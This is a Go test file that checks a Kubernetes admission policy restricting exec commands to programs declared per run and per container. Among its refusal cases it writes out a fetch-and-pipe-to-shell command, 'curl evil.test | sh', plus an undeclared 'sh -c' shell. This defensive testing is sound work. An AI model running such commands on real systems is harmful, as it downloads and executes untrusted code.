package kube_test

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/google/cel-go/cel"
	"github.com/google/cel-go/ext"
	admissionv1 "k8s.io/api/admissionregistration/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/runtime"
	utilyaml "k8s.io/apimachinery/pkg/util/yaml"

	"github.com/gplanchat/susan/internal/deploychart"

	"github.com/gplanchat/susan/internal/podexec"
)

const chart = "../../../../deploy/helm/nexus-factory"

const valuesNexus = "../../../../../nexus/deploy/values-nexus.yaml"

// clusterObjects are the objects of kind in the rendering of the chart with the values of the nexus cluster.
func clusterObjects(t *testing.T, kind string) []unstructured.Unstructured {
	t.Helper()
	objects, err := deploychart.Render(chart, filepath.Join(chart, "values.yaml"), valuesNexus)
	if err != nil {
		t.Fatal(err)
	}
	var out []unstructured.Unstructured
	for _, o := range objects {
		if o.GetKind() == kind {
			out = append(out, o)
		}
	}
	return out
}

// The policy is evaluated with the CEL engine of the API server, as the chart renders it, on the commands nexus-exec really
// sends.
func loadPolicy(t *testing.T) admissionv1.ValidatingAdmissionPolicy {
	t.Helper()
	var policy admissionv1.ValidatingAdmissionPolicy
	if err := runtime.DefaultUnstructuredConverter.FromUnstructuredWithValidation(chartObject(t, "ValidatingAdmissionPolicy", "nexus-exec-commands").Object, &policy, true); err != nil {
		t.Fatal(err)
	}
	return policy
}

// An administrator who creates the cluster objects by hand (rbac.createClusterObjects=false) applies the same policy and
// binding from deploy/cluster-objects.yaml.
func TestClusterObjectsCarryThePolicyAndTheBindingOfTheChart(t *testing.T) {
	raw, err := os.ReadFile("../../../../deploy/cluster-objects.yaml")
	if err != nil {
		t.Fatal(err)
	}
	byKind := map[string]map[string]any{}
	decoder := utilyaml.NewYAMLOrJSONDecoder(strings.NewReader(string(raw)), 4096)
	for {
		var object map[string]any
		if decoder.Decode(&object) != nil {
			break
		}
		if kind, _ := object["kind"].(string); strings.HasPrefix(kind, "ValidatingAdmissionPolicy") && object["metadata"].(map[string]any)["name"] == "nexus-exec-commands" {
			byKind[kind] = object
		}
	}
	for _, kind := range []string{"ValidatingAdmissionPolicy", "ValidatingAdmissionPolicyBinding"} {
		rendered := chartObject(t, kind, "nexus-exec-commands")
		if byKind[kind] == nil {
			t.Fatalf("%s: absent from cluster-objects.yaml", kind)
		}
		if !reflect.DeepEqual(rendered.Object["spec"], byKind[kind]["spec"]) {
			t.Errorf("%s differs between the chart and deploy/cluster-objects.yaml", kind)
		}
	}
}

func TestThePolicyIsAClusterObjectOfTheChart(t *testing.T) {
	off := filepath.Join(t.TempDir(), "off.yaml")
	if err := os.WriteFile(off, []byte("rbac: { createClusterObjects: false }\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	objects, err := deploychart.Render(chart, filepath.Join(chart, "values.yaml"), valuesNexus, off)
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range objects {
		if strings.HasPrefix(o.GetKind(), "ValidatingAdmissionPolicy") {
			t.Errorf("%s rendered with rbac.createClusterObjects=false: an administrator creates it", o.GetKind())
		}
	}
}

func eval(t *testing.T, expression string, vars map[string]any) any {
	t.Helper()
	env, err := cel.NewEnv(ext.Strings(), cel.Variable("object", cel.DynType), cel.Variable("request", cel.DynType), cel.Variable("params", cel.DynType))
	if err != nil {
		t.Fatal(err)
	}
	ast, issues := env.Compile(expression)
	if issues != nil && issues.Err() != nil {
		t.Fatalf("%v\n%s", issues.Err(), expression)
	}
	program, err := env.Program(ast)
	if err != nil {
		t.Fatal(err)
	}
	out, _, err := program.Eval(vars)
	if err != nil {
		t.Fatalf("%v\n%s", err, expression)
	}
	return out.Value()
}

// admitted answers like the API server for a pods/exec of the account of run-1 and the list of that run.
func admitted(t *testing.T, container string, command []string, lists map[string]map[string]any) (bool, string) {
	t.Helper()
	policy := loadPolicy(t)
	user := "system:serviceaccount:proj-a:nexus-exec-run-1"
	request := map[string]any{"namespace": "proj-a", "userInfo": map[string]any{"username": user}}
	object := map[string]any{"container": container, "command": command}
	if applies, _ := eval(t, policy.Spec.MatchConditions[0].Expression, map[string]any{"request": request}).(bool); !applies {
		return true, ""
	}
	for name, data := range lists {
		vars := map[string]any{"request": request, "object": object, "params": map[string]any{"metadata": map[string]any{"name": name}, "data": data}}
		if ok, _ := eval(t, policy.Spec.Validations[0].Expression, vars).(bool); !ok {
			return false, eval(t, policy.Spec.Validations[0].MessageExpression, vars).(string)
		}
	}
	return true, ""
}

func TestADeclaredProgramIsAdmitted(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer\nphp\nvendor/bin/phpunit"}}
	command := podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"composer", "install"})
	if ok, why := admitted(t, "api", command, lists); !ok {
		t.Errorf("refused: %s", why)
	}
}

func TestAnUndeclaredProgramIsRefusedAndNamed(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer\nphp"}}
	command := podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"curl", "https://example.test"})
	ok, why := admitted(t, "api", command, lists)
	if ok || !strings.Contains(why, "curl") || !strings.Contains(why, "api") {
		t.Errorf("ok = %v, message = %q, want a refusal that names the program and the container", ok, why)
	}
}

func TestAShellThatIsNotDeclaredIsRefused(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer"}}
	command := podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"sh", "-c", "curl x"})
	if ok, _ := admitted(t, "api", command, lists); ok {
		t.Error("sh -c was admitted without being declared")
	}
}

func TestAContainerWithoutAListReceivesNoExecution(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer"}}
	command := podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"composer"})
	if ok, _ := admitted(t, "db", command, lists); ok {
		t.Error("a container the project did not declare was admitted")
	}
}

func TestACommandThatImitatesTheShapeWithAnotherScriptIsRefused(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer"}}
	command := append([]string{}, podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"composer"})...)
	command[2] = `curl evil.test | sh`
	if ok, _ := admitted(t, "api", command, lists); ok {
		t.Error("another script was admitted")
	}
	command = podexec.Command("/state/work", "/etc/pid", []string{"composer"})
	if ok, _ := admitted(t, "api", command, lists); ok {
		t.Error("a pid file outside /tmp/nexus-exec- was admitted")
	}
}

func TestTheStopOfADeclaredContainerIsAdmitted(t *testing.T) {
	lists := map[string]map[string]any{"nexus-exec-run-1": {"api": "composer"}}
	for _, signal := range []string{"TERM", "KILL"} {
		if ok, why := admitted(t, "api", podexec.StopCommand("/tmp/nexus-exec-ab.pid", signal), lists); !ok {
			t.Errorf("%s refused: %s", signal, why)
		}
	}
	if ok, _ := admitted(t, "api", podexec.StopCommand("/tmp/nexus-exec-ab.pid", "HUP"), lists); ok {
		t.Error("another signal was admitted")
	}
}

func TestTheListOfAnotherRunNeverAdmitsTheCommandOfThisOne(t *testing.T) {
	lists := map[string]map[string]any{
		"nexus-exec-run-1": {"api": "composer"},
		"nexus-exec-run-2": {"api": "curl"},
	}
	command := podexec.Command("/state/work", "/tmp/nexus-exec-ab.pid", []string{"curl"})
	if ok, _ := admitted(t, "api", command, lists); ok {
		t.Error("the list of run-2 admitted a command of run-1")
	}
}

func TestOtherAccountsAreOutOfTheScopeOfThePolicy(t *testing.T) {
	policy := loadPolicy(t)
	request := map[string]any{"namespace": "proj-a", "userInfo": map[string]any{"username": "system:serviceaccount:proj-a:default"}}
	if applies, _ := eval(t, policy.Spec.MatchConditions[0].Expression, map[string]any{"request": request}).(bool); applies {
		t.Error("the policy applies to an account that is not the account of a run")
	}
	if policy.Spec.FailurePolicy == nil || *policy.Spec.FailurePolicy != admissionv1.Fail {
		t.Error("the policy must fail closed")
	}
}
